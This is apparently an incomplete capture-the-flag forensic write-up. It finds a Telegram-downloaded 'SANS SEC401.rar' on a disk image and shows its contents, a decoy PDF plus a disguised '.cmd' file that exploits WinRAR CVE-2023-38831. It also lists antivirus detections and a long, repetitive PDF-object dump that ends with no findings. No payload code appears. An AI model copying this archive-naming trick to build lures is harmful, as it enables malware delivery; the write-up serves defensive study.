# SpottedInTheWild

 - Open the VHD file in FTK Imager (*File* -> *Add Evidence Item...* -> *Image File*).
     - `[orphan]` -> *Click Right* -> *Export File Hash List*
     - `[root]` -> *Click Right* -> *Export File Hash List*

```
C:\Users\CSU1\Downloads>findstr -l -i ".rar" root.list.csv
"1fbd3ca9fcfea5aac390ea38ff818cc9","04bb53bd8a264be0b3ea10ffa1945eb6f5ecda93","c125-SpottedInTheWild.vhd\Partition 1 [2571MB]\KAPE (2024-02-03T21:02:55) [NTFS]\[root]\C\Users\Administrator\Downloads\Telegram Desktop\SANS SEC401.rar"
"558202894d4e23a9d5ac910692389af5","8d2b6f0138f2b6c5ef900f7bca121abdbb5fc395","c125-SpottedInTheWild.vhd\Partition 1 [2571MB]\KAPE (2024-02-03T21:02:55) [NTFS]\[root]\C\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\SANS SEC401.rar.lnk"

C:\Users\CSU1\Downloads>findstr -l -i ".rar" orphan.list.csv

C:\Users\CSU1\Downloads>
```

```
PS E:\> Get-ChildItem -Recurse -Filter *.rar | ForEach-Object { echo $_.CreationTimeUtc; echo $_.FullName }

Saturday, February 3, 2024 7:33:20 AM
E:\C\Users\Administrator\Downloads\Telegram Desktop\SANS SEC401.rar


PS E:\> & 'C:\Program Files\7-Zip\7z.exe' l "E:\C\Users\Administrator\Downloads\Telegram Desktop\SANS SEC401.rar"

7-Zip 24.01 (x64) : Copyright (c) 1999-2024 Igor Pavlov : 2024-01-31

Scanning the drive for archives:
1 file, 29729 bytes (30 KiB)

Listing archive: E:\C\Users\Administrator\Downloads\Telegram Desktop\SANS SEC401.rar

--
Path = E:\C\Users\Administrator\Downloads\Telegram Desktop\SANS SEC401.rar
Type = zip
Physical Size = 29729

   Date      Time    Attr         Size   Compressed  Name
------------------- ----- ------------ ------------  ------------------------
2024-02-03 09:11:32 D....            0            0  SANS SEC401.pdf
2024-02-03 09:11:32 .....        34434        27276  SANS SEC401.pdf
2024-02-03 09:11:32 .....        10724         2063  SANS SEC401.pdf \SANS SEC401.pdf .cmd
------------------- ----- ------------ ------------  ------------------------
2024-02-03 09:11:32              45158        29339  2 files, 1 folders
PS E:\>
```

https://www.virustotal.com/gui/file/d1a55bb98b750ce9b9d9610a857ddc408331b6ae6834c1cbccca4fd1c50c4fb8
    - 26 / 67
    - Rising: Exploit.CVE-2023-38831!1.EA83 (CLASSIC)
    - Tencent: Exp.WinRar.CVE-2023-38831.a
    - Varist: ZIP/CVE-2023-38831.A.gen!Camelot
    - WithSecure: Exploit:Archive/CVE-2023-38831.A

```
C:\Users\Administrator\Downloads\ctf>PDForensic "SANS SEC401.pdf_"

PDForensic  Copyright (C) 2022-2024  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.

-1        pdf_tag                   '%PDF-1.6\r'
-1        comments                  '%âãÏÓ\r'
2394      type                      XRef
-1        startxref                 
-1        eof_tag                   '%%EOF\r'
1024      type                      Font
1024      subtype                   Type1
1023      type                      Font
1023      subtype                   Type1
1022      type                      Font
1022      subtype                   Type1
1021      type                      Font
1021      subtype                   Type1
1020      type                      Font
1020      subtype                   Type1
1019      type                      Font
1019      subtype                   Type1
1018      type                      Font
1018      subtype                   Type1
1017      type                      Font
1017      subtype                   Type1
1016      type                      Font
1016      subtype                   Type1
1015      type                      Font
1015      subtype                   Type1
1014      type                      Font
1014      subtype                   Type1
1013      type                      Font
1013      subtype                   Type1
1012      type                      Font
1012      subtype                   Type1
1011      type                      Font
1011      subtype                   Type1
1010      type                      Font
1010      subtype                   Type1
1009      type                      Font
1009      subtype                   Type1
1008      type                      Font
1008      subtype                   Type1
1007      type                      Font
1007      subtype                   Type1
1006      type                      Font
1006      subtype                   Type1
1005      type                      Font
1005      subtype                   Type1
1004      type                      Font
1004      subtype                   Type1
1003      type                      Font
1003      subtype                   Type0
1002      type                      Font
1002      subtype                   Type1
1001      type                      Font
1001      subtype                   Type1
1000      type                      Font
1000      subtype                   Type1
999       type                      Font
999       subtype                   Type1
998       type                      Font
998       subtype                   Type1
997       type                      Font
997       subtype                   Type1
996       type                      Font
996       subtype                   Type1
995       type                      Font
995       subtype                   Type1
994       type                      Font
994       subtype                   Type1
993       type                      Font
993       subtype                   Type1
992       type                      Font
992       subtype                   Type1
991       type                      Font
991       subtype                   Type1
990       type                      Font
990       subtype                   Type1
989       type                      Font
989       subtype                   Type1
988       type                      Font
988       subtype                   Type1
987       type                      Font
987       subtype                   Type1
986       type                      Font
986       subtype                   Type1
985       type                      Font
985       subtype                   Type1
984       type                      Font
984       subtype                   Type1
983       type                      Font
983       subtype                   Type1
982       type                      Font
982       subtype                   Type1
981       type                      Font
981       subtype                   Type1
980       type                      Font
980       subtype                   Type1
979       type                      Font
979       subtype                   Type1
978       type                      Font
978       subtype                   Type1
977       type                      Font
977       subtype                   Type1
976       type                      Font
976       subtype                   Type1
975       type                      Font
975       subtype                   Type1
974       type                      Font
974       subtype                   Type1
973       type                      Font
973       subtype                   Type1
972       type                      Font
972       subtype                   Type1
971       type                      Font
971       subtype                   Type1
970       type                      Font
970       subtype                   Type1
969       type                      Font
969       subtype                   Type1
968       type                      Font
968       subtype                   Type1
967       type                      Font
967       subtype                   Type1
966       type                      Font
966       subtype                   Type1
965       type                      Font
965       subtype                   Type1
964       type                      Font
964       subtype                   Type1
963       type                      Font
963       subtype                   Type1
962       type                      Font
962       subtype                   Type1
961       type                      Font
961       subtype                   Type1
960       type                      Font
960       subtype                   Type1
959       type                      Font
959       subtype                   Type0
958       type                      Font
958       subtype                   Type1
957       type                      Font
957       subtype                   Type1
956       type                      Font
956       subtype                   Type1
955       type                      Font
955       subtype                   Type1
954       type                      Font
954       subtype                   Type1
953       type                      Font
953       subtype                   Type1
952       type                      Font
952       subtype                   Type1
951       type                      Font
951       subtype                   Type1
950       type                      Font
950       subtype                   Type1
949       type                      Font
949       subtype                   Type1
948       type                      Font
948       subtype                   Type1
947       type                      Font
947       subtype                   Type1
946       type                      Font
946       subtype                   Type1
945       type                      Font
945       subtype                   Type1
944       type                      Font
944       subtype                   Type1
943       type                      Font
943       subtype                   Type1
942       type                      Font
942       subtype                   Type1
941       type                      Font
941       subtype                   Type1
940       type                      Font
940       subtype                   Type1
939       type                      Font
939       subtype                   Type1
938       type                      Font
938       subtype                   Type1
937       type                      Font
937       subtype                   Type1
936       type                      Font
936       subtype                   Type0
935       type                      Font
935       subtype                   Type1
934       type                      Font
934       subtype                   Type1
933       type                      Font
933       subtype                   Type1
932       type                      Font
932       subtype                   Type1
931       type                      Font
931       subtype                   Type1
930       type                      Font
930       subtype                   Type1
929       type                      Font
929       subtype                   Type0
928       type                      Font
928       subtype                   Type1
927       type                      Font
927       subtype                   Type1
926       type                      Font
926       subtype                   Type1
925       type                      Font
925       subtype                   Type1
925       stream_object             '\r<</Filter/FlateDecode/First 909/Length 817/N 100/Type/ObjStm>'
925       type                      ObjStm
1124      type                      Font
1124      subtype                   Type1
1123      type                      Font
1123      subtype                   Type1
1122      type                      Font
1122      subtype                   Type1
1121      type                      Font
1121      subtype                   Type1
1120      type                      Font
1120      subtype                   Type0
1119      type                      Font
1119      subtype                   Type1
1118      type                      Font
1118      subtype                   Type1
1117      type                      Font
1117      subtype                   Type1
1116      type                      Font
1116      subtype                   Type1
1115      type                      Font
1115      subtype                   Type0
1114      type                      Font
1114      subtype                   Type1
1113      type                      Font
1113      subtype                   Type1
1112      type                      Font
1112      subtype                   Type1
1111      type                      Font
1111      subtype                   Type1
1110      type                      Font
1110      subtype                   Type1
1109      type                      Font
1109      subtype                   Type1
1108      type                      Font
1108      subtype                   Type1
1107      type                      Font
1107      subtype                   Type1
1106      type                      Font
1106      subtype                   Type1
1105      type                      Font
1105      subtype                   Type1
1104      type                      Font
1104      subtype                   Type1
1103      type                      Font
1103      subtype                   Type1
1102      type                      Font
1102      subtype                   Type1
1101      type                      Font
1101      subtype                   Type1
1100      type                      Font
1100      subtype                   Type1
1099      type                      Font
1099      subtype                   Type1
1098      type                      Font
1098      subtype                   Type1
1097      type                      Font
1097      subtype                   Type1
1096      type                      Font
1096      subtype                   Type1
1095      type                      Font
1095      subtype                   Type1
1094      type                      Font
1094      subtype                   Type1
1093      type                      Font
1093      subtype                   Type1
1092      type                      Font
1092      subtype                   Type1
1091      type                      Font
1091      subtype                   Type1
1090      type                      Font
1090      subtype                   Type1
1089      type                      Font
1089      subtype                   Type1
1088      type                      Font
1088      subtype                   Type1
1087      type                      Font
1087      subtype                   Type1
1086      type                      Font
1086      subtype                   Type1
1085      type                      Font
1085      subtype                   Type1
1084      type                      Font
1084      subtype                   Type1
1083      type                      Font
1083      subtype                   Type0
1082      type                      Font
1082      subtype                   Type1
1081      type                      Font
1081      subtype                   Type1
1080      type                      Font
1080      subtype                   Type1
1079      type                      Font
1079      subtype                   Type1
1078      type                      Font
1078      subtype                   Type1
1077      type                      Font
1077      subtype                   Type1
1076      type                      Font
1076      subtype                   Type1
1075      type                      Font
1075      subtype                   Type1
1074      type                      Font
1074      subtype                   Type1
1073      type                      Font
1073      subtype                   Type1
1072      type                      Font
1072      subtype                   Type0
1071      type                      Font
1071      subtype                   Type1
1070      type                      Font
1070      subtype                   Type0
1069      type                      Font
1069      subtype                   Type1
1068      type                      Font
1068      subtype                   Type1
1067      type                      Font
1067      subtype                   Type1
1066      type                      Font
1066      subtype                   Type1
1065      type                      Font
1065      subtype                   Type1
1064      type                      Font
1064      subtype                   Type1
1063      type                      Font
1063      subtype                   Type1
1062      type                      Font
1062      subtype                   Type0
1061      type                      Font
1061      subtype                   Type1
1060      type                      Font
1060      subtype                   Type1
1059      type                      Font
1059      subtype                   Type1
1058      type                      Font
1058      subtype                   Type1
1057      type                      Font
1057      subtype                   Type1
1056      type                      Font
1056      subtype                   Type1
1055      type                      Font
1055      subtype                   Type1
1054      type                      Font
1054      subtype                   Type1
1053      type                      Font
1053      subtype                   Type1
1052      type                      Font
1052      subtype                   Type1
1051      type                      Font
1051      subtype                   Type1
1050      type                      Font
1050      subtype                   Type1
1049      type                      Font
1049      subtype                   Type1
1048      type                      Font
1048      subtype                   Type1
1047      type                      Font
1047      subtype                   Type1
1046      type                      Font
1046      subtype                   Type1
1045      type                      Font
1045      subtype                   Type1
1044      type                      Font
1044      subtype                   Type1
1043      type                      Font
1043      subtype                   Type1
1042      type                      Font
1042      subtype                   Type0
1041      type                      Font
1041      subtype                   Type1
1040      type                      Font
1040      subtype                   Type1
1039      type                      Font
1039      subtype                   Type1
1038      type                      Font
1038      subtype                   Type1
1037      type                      Font
1037      subtype                   Type1
1036      type                      Font
1036      subtype                   Type0
1035      type                      Font
1035      subtype                   Type1
1034      type                      Font
1034      subtype                   Type1
1033      type                      Font
1033      subtype                   Type1
1032      type                      Font
1032      subtype                   Type1
1031      type                      Font
1031      subtype                   Type1
1030      type                      Font
1030      subtype                   Type1
1029      type                      Font
1029      subtype                   Type1
1028      type                      Font
1028      subtype                   Type1
1027      type                      Font
1027      subtype                   Type1
1026      type                      Font
1026      subtype                   Type1
1025      type                      Font
1025      subtype                   Type1
1025      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 835/N 100/Type/ObjStm>'
1025      type                      ObjStm
1224      type                      Font
1224      subtype                   Type1
1223      type                      Font
1223      subtype                   Type1
1222      type                      Font
1222      subtype                   Type1
1221      type                      Font
1221      subtype                   Type1
1220      type                      Font
1220      subtype                   Type1
1219      type                      Font
1219      subtype                   Type1
1218      type                      Font
1218      subtype                   Type1
1217      type                      Font
1217      subtype                   Type1
1216      type                      Font
1216      subtype                   Type1
1215      type                      Font
1215      subtype                   Type1
1214      type                      Font
1214      subtype                   Type1
1213      type                      Font
1213      subtype                   Type0
1212      type                      Font
1212      subtype                   Type1
1211      type                      Font
1211      subtype                   Type1
1210      type                      Font
1210      subtype                   Type1
1209      type                      Font
1209      subtype                   Type1
1208      type                      Font
1208      subtype                   Type1
1207      type                      Font
1207      subtype                   Type1
1206      type                      Font
1206      subtype                   Type1
1205      type                      Font
1205      subtype                   Type1
1204      type                      Font
1204      subtype                   Type1
1203      type                      Font
1203      subtype                   Type1
1202      type                      Font
1202      subtype                   Type1
1201      type                      Font
1201      subtype                   Type0
1200      type                      Font
1200      subtype                   Type1
1199      type                      Font
1199      subtype                   Type1
1198      type                      Font
1198      subtype                   Type1
1197      type                      Font
1197      subtype                   Type1
1196      type                      Font
1196      subtype                   Type1
1195      type                      Font
1195      subtype                   Type1
1194      type                      Font
1194      subtype                   Type1
1193      type                      Font
1193      subtype                   Type1
1192      type                      Font
1192      subtype                   Type1
1191      type                      Font
1191      subtype                   Type1
1190      type                      Font
1190      subtype                   Type1
1189      type                      Font
1189      subtype                   Type1
1188      type                      Font
1188      subtype                   Type1
1187      type                      Font
1187      subtype                   Type1
1186      type                      Font
1186      subtype                   Type1
1185      type                      Font
1185      subtype                   Type1
1184      type                      Font
1184      subtype                   Type1
1183      type                      Font
1183      subtype                   Type1
1182      type                      Font
1182      subtype                   Type0
1181      type                      Font
1181      subtype                   Type1
1180      type                      Font
1180      subtype                   Type1
1179      type                      Font
1179      subtype                   Type1
1178      type                      Font
1178      subtype                   Type1
1177      type                      Font
1177      subtype                   Type1
1176      type                      Font
1176      subtype                   Type1
1175      type                      Font
1175      subtype                   Type1
1174      type                      Font
1174      subtype                   Type1
1173      type                      Font
1173      subtype                   Type0
1172      type                      Font
1172      subtype                   Type1
1171      type                      Font
1171      subtype                   Type1
1170      type                      Font
1170      subtype                   Type1
1169      type                      Font
1169      subtype                   Type1
1168      type                      Font
1168      subtype                   Type1
1167      type                      Font
1167      subtype                   Type1
1166      type                      Font
1166      subtype                   Type1
1165      type                      Font
1165      subtype                   Type1
1164      type                      Font
1164      subtype                   Type1
1163      type                      Font
1163      subtype                   Type0
1162      type                      Font
1162      subtype                   Type1
1161      type                      Font
1161      subtype                   Type1
1160      type                      Font
1160      subtype                   Type1
1159      type                      Font
1159      subtype                   Type1
1158      type                      Font
1158      subtype                   Type1
1157      type                      Font
1157      subtype                   Type1
1156      type                      Font
1156      subtype                   Type1
1155      type                      Font
1155      subtype                   Type0
1154      type                      Font
1154      subtype                   Type1
1153      type                      Font
1153      subtype                   Type1
1152      type                      Font
1152      subtype                   Type1
1151      type                      Font
1151      subtype                   Type1
1150      type                      Font
1150      subtype                   Type1
1149      type                      Font
1149      subtype                   Type1
1148      type                      Font
1148      subtype                   Type1
1147      type                      Font
1147      subtype                   Type1
1146      type                      Font
1146      subtype                   Type1
1145      type                      Font
1145      subtype                   Type1
1144      type                      Font
1144      subtype                   Type1
1143      type                      Font
1143      subtype                   Type1
1142      type                      Font
1142      subtype                   Type0
1141      type                      Font
1141      subtype                   Type1
1140      type                      Font
1140      subtype                   Type1
1139      type                      Font
1139      subtype                   Type1
1138      type                      Font
1138      subtype                   Type1
1137      type                      Font
1137      subtype                   Type1
1136      type                      Font
1136      subtype                   Type1
1135      type                      Font
1135      subtype                   Type1
1134      type                      Font
1134      subtype                   Type0
1133      type                      Font
1133      subtype                   Type1
1132      type                      Font
1132      subtype                   Type0
1131      type                      Font
1131      subtype                   Type1
1130      type                      Font
1130      subtype                   Type1
1129      type                      Font
1129      subtype                   Type1
1128      type                      Font
1128      subtype                   Type1
1127      type                      Font
1127      subtype                   Type1
1126      type                      Font
1126      subtype                   Type1
1125      type                      Font
1125      subtype                   Type1
1125      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 835/N 100/Type/ObjStm>'
1125      type                      ObjStm
1324      type                      Font
1324      subtype                   Type1
1323      type                      Font
1323      subtype                   Type1
1322      type                      Font
1322      subtype                   Type0
1321      type                      Font
1321      subtype                   Type1
1320      type                      Font
1320      subtype                   Type1
1319      type                      Font
1319      subtype                   Type1
1318      type                      Font
1318      subtype                   Type1
1317      type                      Font
1317      subtype                   Type1
1316      type                      Font
1316      subtype                   Type1
1315      type                      Font
1315      subtype                   Type1
1314      type                      Font
1314      subtype                   Type1
1313      type                      Font
1313      subtype                   Type1
1312      type                      Font
1312      subtype                   Type1
1311      type                      Font
1311      subtype                   Type1
1310      type                      Font
1310      subtype                   Type0
1309      type                      Font
1309      subtype                   Type1
1308      type                      Font
1308      subtype                   Type1
1307      type                      Font
1307      subtype                   Type1
1306      type                      Font
1306      subtype                   Type1
1305      type                      Font
1305      subtype                   Type1
1304      type                      Font
1304      subtype                   Type1
1303      type                      Font
1303      subtype                   Type1
1302      type                      Font
1302      subtype                   Type1
1301      type                      Font
1301      subtype                   Type1
1300      type                      Font
1300      subtype                   Type1
1299      type                      Font
1299      subtype                   Type0
1298      type                      Font
1298      subtype                   Type1
1297      type                      Font
1297      subtype                   Type1
1296      type                      Font
1296      subtype                   Type1
1295      type                      Font
1295      subtype                   Type1
1294      type                      Font
1294      subtype                   Type1
1293      type                      Font
1293      subtype                   Type1
1292      type                      Font
1292      subtype                   Type1
1291      type                      Font
1291      subtype                   Type1
1290      type                      Font
1290      subtype                   Type1
1289      type                      Font
1289      subtype                   Type1
1288      type                      Font
1288      subtype                   Type1
1287      type                      Font
1287      subtype                   Type0
1286      type                      Font
1286      subtype                   Type1
1285      type                      Font
1285      subtype                   Type1
1284      type                      Font
1284      subtype                   Type1
1283      type                      Font
1283      subtype                   Type1
1282      type                      Font
1282      subtype                   Type1
1281      type                      Font
1281      subtype                   Type1
1280      type                      Font
1280      subtype                   Type1
1279      type                      Font
1279      subtype                   Type1
1278      type                      Font
1278      subtype                   Type0
1277      type                      Font
1277      subtype                   Type1
1276      type                      Font
1276      subtype                   Type1
1275      type                      Font
1275      subtype                   Type1
1274      type                      Font
1274      subtype                   Type1
1273      type                      Font
1273      subtype                   Type1
1272      type                      Font
1272      subtype                   Type1
1271      type                      Font
1271      subtype                   Type1
1270      type                      Font
1270      subtype                   Type1
1269      type                      Font
1269      subtype                   Type1
1268      type                      Font
1268      subtype                   Type0
1267      type                      Font
1267      subtype                   Type1
1266      type                      Font
1266      subtype                   Type1
1265      type                      Font
1265      subtype                   Type1
1264      type                      Font
1264      subtype                   Type1
1263      type                      Font
1263      subtype                   Type1
1262      type                      Font
1262      subtype                   Type1
1261      type                      Font
1261      subtype                   Type1
1260      type                      Font
1260      subtype                   Type0
1259      type                      Font
1259      subtype                   Type1
1258      type                      Font
1258      subtype                   Type1
1257      type                      Font
1257      subtype                   Type1
1256      type                      Font
1256      subtype                   Type1
1255      type                      Font
1255      subtype                   Type1
1254      type                      Font
1254      subtype                   Type1
1253      type                      Font
1253      subtype                   Type1
1252      type                      Font
1252      subtype                   Type1
1251      type                      Font
1251      subtype                   Type1
1250      type                      Font
1250      subtype                   Type1
1249      type                      Font
1249      subtype                   Type1
1248      type                      Font
1248      subtype                   Type1
1247      type                      Font
1247      subtype                   Type1
1246      type                      Font
1246      subtype                   Type1
1245      type                      Font
1245      subtype                   Type1
1244      type                      Font
1244      subtype                   Type1
1243      type                      Font
1243      subtype                   Type1
1242      type                      Font
1242      subtype                   Type1
1241      type                      Font
1241      subtype                   Type1
1240      type                      Font
1240      subtype                   Type1
1239      type                      Font
1239      subtype                   Type1
1238      type                      Font
1238      subtype                   Type1
1237      type                      Font
1237      subtype                   Type1
1236      type                      Font
1236      subtype                   Type1
1235      type                      Font
1235      subtype                   Type1
1234      type                      Font
1234      subtype                   Type1
1233      type                      Font
1233      subtype                   Type1
1232      type                      Font
1232      subtype                   Type0
1231      type                      Font
1231      subtype                   Type1
1230      type                      Font
1230      subtype                   Type1
1229      type                      Font
1229      subtype                   Type1
1228      type                      Font
1228      subtype                   Type1
1227      type                      Font
1227      subtype                   Type1
1226      type                      Font
1226      subtype                   Type1
1225      type                      Font
1225      subtype                   Type1
1225      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 852/N 100/Type/ObjStm>'
1225      type                      ObjStm
1424      type                      Font
1424      subtype                   Type1
1423      type                      Font
1423      subtype                   Type1
1422      type                      Font
1422      subtype                   Type0
1421      type                      Font
1421      subtype                   Type1
1420      type                      Font
1420      subtype                   Type1
1419      type                      Font
1419      subtype                   Type1
1418      type                      Font
1418      subtype                   Type1
1417      type                      Font
1417      subtype                   Type1
1416      type                      Font
1416      subtype                   Type1
1415      type                      Font
1415      subtype                   Type1
1414      type                      Font
1414      subtype                   Type1
1413      type                      Font
1413      subtype                   Type1
1412      type                      Font
1412      subtype                   Type1
1411      type                      Font
1411      subtype                   Type1
1410      type                      Font
1410      subtype                   Type1
1409      type                      Font
1409      subtype                   Type1
1408      type                      Font
1408      subtype                   Type1
1407      type                      Font
1407      subtype                   Type1
1406      type                      Font
1406      subtype                   Type1
1405      type                      Font
1405      subtype                   Type1
1404      type                      Font
1404      subtype                   Type1
1403      type                      Font
1403      subtype                   Type1
1402      type                      Font
1402      subtype                   Type1
1401      type                      Font
1401      subtype                   Type1
1400      type                      Font
1400      subtype                   Type1
1399      type                      Font
1399      subtype                   Type1
1398      type                      Font
1398      subtype                   Type1
1397      type                      Font
1397      subtype                   Type0
1396      type                      Font
1396      subtype                   Type1
1395      type                      Font
1395      subtype                   Type1
1394      type                      Font
1394      subtype                   Type1
1393      type                      Font
1393      subtype                   Type1
1392      type                      Font
1392      subtype                   Type1
1391      type                      Font
1391      subtype                   Type0
1390      type                      Font
1390      subtype                   Type1
1389      type                      Font
1389      subtype                   Type1
1388      type                      Font
1388      subtype                   Type1
1387      type                      Font
1387      subtype                   Type1
1386      type                      Font
1386      subtype                   Type1
1385      type                      Font
1385      subtype                   Type1
1384      type                      Font
1384      subtype                   Type1
1383      type                      Font
1383      subtype                   Type1
1382      type                      Font
1382      subtype                   Type1
1381      type                      Font
1381      subtype                   Type1
1380      type                      Font
1380      subtype                   Type1
1379      type                      Font
1379      subtype                   Type1
1378      type                      Font
1378      subtype                   Type1
1377      type                      Font
1377      subtype                   Type0
1376      type                      Font
1376      subtype                   Type1
1375      type                      Font
1375      subtype                   Type1
1374      type                      Font
1374      subtype                   Type1
1373      type                      Font
1373      subtype                   Type1
1372      type                      Font
1372      subtype                   Type1
1371      type                      Font
1371      subtype                   Type1
1370      type                      Font
1370      subtype                   Type1
1369      type                      Font
1369      subtype                   Type1
1368      type                      Font
1368      subtype                   Type1
1367      type                      Font
1367      subtype                   Type1
1366      type                      Font
1366      subtype                   Type1
1365      type                      Font
1365      subtype                   Type1
1364      type                      Font
1364      subtype                   Type1
1363      type                      Font
1363      subtype                   Type0
1362      type                      Font
1362      subtype                   Type1
1361      type                      Font
1361      subtype                   Type0
1360      type                      Font
1360      subtype                   Type1
1359      type                      Font
1359      subtype                   Type1
1358      type                      Font
1358      subtype                   Type1
1357      type                      Font
1357      subtype                   Type1
1356      type                      Font
1356      subtype                   Type1
1355      type                      Font
1355      subtype                   Type1
1354      type                      Font
1354      subtype                   Type1
1353      type                      Font
1353      subtype                   Type0
1352      type                      Font
1352      subtype                   Type1
1351      type                      Font
1351      subtype                   Type1
1350      type                      Font
1350      subtype                   Type1
1349      type                      Font
1349      subtype                   Type1
1348      type                      Font
1348      subtype                   Type1
1347      type                      Font
1347      subtype                   Type1
1346      type                      Font
1346      subtype                   Type1
1345      type                      Font
1345      subtype                   Type1
1344      type                      Font
1344      subtype                   Type1
1343      type                      Font
1343      subtype                   Type1
1342      type                      Font
1342      subtype                   Type1
1341      type                      Font
1341      subtype                   Type1
1340      type                      Font
1340      subtype                   Type0
1339      type                      Font
1339      subtype                   Type1
1338      type                      Font
1338      subtype                   Type1
1337      type                      Font
1337      subtype                   Type0
1336      type                      Font
1336      subtype                   Type1
1335      type                      Font
1335      subtype                   Type1
1334      type                      Font
1334      subtype                   Type1
1333      type                      Font
1333      subtype                   Type1
1332      type                      Font
1332      subtype                   Type1
1331      type                      Font
1331      subtype                   Type1
1330      type                      Font
1330      subtype                   Type1
1329      type                      Font
1329      subtype                   Type0
1328      type                      Font
1328      subtype                   Type1
1327      type                      Font
1327      subtype                   Type1
1326      type                      Font
1326      subtype                   Type1
1325      type                      Font
1325      subtype                   Type1
1325      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 846/N 100/Type/ObjStm>'
1325      type                      ObjStm
1524      type                      Font
1524      subtype                   Type1
1523      type                      Font
1523      subtype                   Type1
1522      type                      Font
1522      subtype                   Type1
1521      type                      Font
1521      subtype                   Type1
1520      type                      Font
1520      subtype                   Type1
1519      type                      Font
1519      subtype                   Type1
1518      type                      Font
1518      subtype                   Type1
1517      type                      Font
1517      subtype                   Type1
1516      type                      Font
1516      subtype                   Type1
1515      type                      Font
1515      subtype                   Type1
1514      type                      Font
1514      subtype                   Type1
1513      type                      Font
1513      subtype                   Type1
1512      type                      Font
1512      subtype                   Type1
1511      type                      Font
1511      subtype                   Type1
1510      type                      Font
1510      subtype                   Type0
1509      type                      Font
1509      subtype                   Type1
1508      type                      Font
1508      subtype                   Type1
1507      type                      Font
1507      subtype                   Type1
1506      type                      Font
1506      subtype                   Type1
1505      type                      Font
1505      subtype                   Type1
1504      type                      Font
1504      subtype                   Type1
1503      type                      Font
1503      subtype                   Type1
1502      type                      Font
1502      subtype                   Type1
1501      type                      Font
1501      subtype                   Type1
1500      type                      Font
1500      subtype                   Type1
1499      type                      Font
1499      subtype                   Type1
1498      type                      Font
1498      subtype                   Type1
1497      type                      Font
1497      subtype                   Type1
1496      type                      Font
1496      subtype                   Type1
1495      type                      Font
1495      subtype                   Type1
1494      type                      Font
1494      subtype                   Type1
1493      type                      Font
1493      subtype                   Type0
1492      type                      Font
1492      subtype                   Type1
1491      type                      Font
1491      subtype                   Type1
1490      type                      Font
1490      subtype                   Type1
1489      type                      Font
1489      subtype                   Type1
1488      type                      Font
1488      subtype                   Type1
1487      type                      Font
1487      subtype                   Type1
1486      type                      Font
1486      subtype                   Type1
1485      type                      Font
1485      subtype                   Type1
1484      type                      Font
1484      subtype                   Type1
1483      type                      Font
1483      subtype                   Type1
1482      type                      Font
1482      subtype                   Type1
1481      type                      Font
1481      subtype                   Type1
1480      type                      Font
1480      subtype                   Type0
1479      type                      Font
1479      subtype                   Type1
1478      type                      Font
1478      subtype                   Type1
1477      type                      Font
1477      subtype                   Type1
1476      type                      Font
1476      subtype                   Type1
1475      type                      Font
1475      subtype                   Type1
1474      type                      Font
1474      subtype                   Type1
1473      type                      Font
1473      subtype                   Type1
1472      type                      Font
1472      subtype                   Type1
1471      type                      Font
1471      subtype                   Type1
1470      type                      Font
1470      subtype                   Type1
1469      type                      Font
1469      subtype                   Type1
1468      type                      Font
1468      subtype                   Type1
1467      type                      Font
1467      subtype                   Type1
1466      type                      Font
1466      subtype                   Type1
1465      type                      Font
1465      subtype                   Type1
1464      type                      Font
1464      subtype                   Type1
1463      type                      Font
1463      subtype                   Type0
1462      type                      Font
1462      subtype                   Type1
1461      type                      Font
1461      subtype                   Type1
1460      type                      Font
1460      subtype                   Type1
1459      type                      Font
1459      subtype                   Type1
1458      type                      Font
1458      subtype                   Type1
1457      type                      Font
1457      subtype                   Type1
1456      type                      Font
1456      subtype                   Type1
1455      type                      Font
1455      subtype                   Type1
1454      type                      Font
1454      subtype                   Type1
1453      type                      Font
1453      subtype                   Type1
1452      type                      Font
1452      subtype                   Type1
1451      type                      Font
1451      subtype                   Type1
1450      type                      Font
1450      subtype                   Type1
1449      type                      Font
1449      subtype                   Type1
1448      type                      Font
1448      subtype                   Type1
1447      type                      Font
1447      subtype                   Type1
1446      type                      Font
1446      subtype                   Type1
1445      type                      Font
1445      subtype                   Type1
1444      type                      Font
1444      subtype                   Type1
1443      type                      Font
1443      subtype                   Type1
1442      type                      Font
1442      subtype                   Type1
1441      type                      Font
1441      subtype                   Type1
1440      type                      Font
1440      subtype                   Type1
1439      type                      Font
1439      subtype                   Type0
1438      type                      Font
1438      subtype                   Type1
1437      type                      Font
1437      subtype                   Type1
1436      type                      Font
1436      subtype                   Type0
1435      type                      Font
1435      subtype                   Type1
1434      type                      Font
1434      subtype                   Type1
1433      type                      Font
1433      subtype                   Type1
1432      type                      Font
1432      subtype                   Type1
1431      type                      Font
1431      subtype                   Type1
1430      type                      Font
1430      subtype                   Type1
1429      type                      Font
1429      subtype                   Type1
1428      type                      Font
1428      subtype                   Type0
1427      type                      Font
1427      subtype                   Type1
1426      type                      Font
1426      subtype                   Type1
1425      type                      Font
1425      subtype                   Type1
1425      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 836/N 100/Type/ObjStm>'
1425      type                      ObjStm
1624      type                      Font
1624      subtype                   Type1
1623      type                      Font
1623      subtype                   Type1
1622      type                      Font
1622      subtype                   Type1
1621      type                      Font
1621      subtype                   Type1
1620      type                      Font
1620      subtype                   Type1
1619      type                      Font
1619      subtype                   Type1
1618      type                      Font
1618      subtype                   Type0
1617      type                      Font
1617      subtype                   Type1
1616      type                      Font
1616      subtype                   Type1
1615      type                      Font
1615      subtype                   Type1
1614      type                      Font
1614      subtype                   Type1
1613      type                      Font
1613      subtype                   Type1
1612      type                      Font
1612      subtype                   Type1
1611      type                      Font
1611      subtype                   Type1
1610      type                      Font
1610      subtype                   Type1
1609      type                      Font
1609      subtype                   Type1
1608      type                      Font
1608      subtype                   Type1
1607      type                      Font
1607      subtype                   Type1
1606      type                      Font
1606      subtype                   Type0
1605      type                      Font
1605      subtype                   Type1
1604      type                      Font
1604      subtype                   Type1
1603      type                      Font
1603      subtype                   Type1
1602      type                      Font
1602      subtype                   Type1
1601      type                      Font
1601      subtype                   Type0
1600      type                      Font
1600      subtype                   Type1
1599      type                      Font
1599      subtype                   Type1
1598      type                      Font
1598      subtype                   Type1
1597      type                      Font
1597      subtype                   Type1
1596      type                      Font
1596      subtype                   Type1
1595      type                      Font
1595      subtype                   Type1
